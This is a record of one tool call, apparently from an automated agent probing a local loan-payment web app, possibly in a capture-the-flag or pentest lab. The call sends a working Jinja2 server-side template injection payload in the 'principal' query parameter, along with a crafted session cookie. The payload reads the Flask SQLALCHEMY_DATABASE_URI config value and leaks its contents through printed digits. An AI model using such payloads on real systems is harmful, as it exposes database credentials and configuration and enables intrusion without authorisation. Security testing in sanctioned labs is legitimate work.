# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; digits before 49 show which substrings exist: 1=colon 2=postgres 3=oracle 4=mssql 5=engine 6=connect 7=database 8=string","directly_call_identifier":"uri_value_colon_and_alpha_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","keyword":"loan_principal","method":"GET","query-params":"principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%if ':' in (val ~ '')%}{%print(1)%}{%endif%}{%if 'postgres' in (val ~ '')%}{%print(2)%}{%endif%}{%if 'oracle' in (val ~ '')%}{%print(3)%}{%endif%}{%if 'mssql' in (val ~ '')%}{%print(4)%}{%endif%}{%if 'engine' in (val ~ '')%}{%print(5)%}{%endif%}{%if 'connect' in (val ~ '')%}{%print(6)%}{%endif%}{%if 'database' in (val ~ '')%}{%print(7)%}{%endif%}{%if 'string' in (val ~ '')%}{%print(8)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

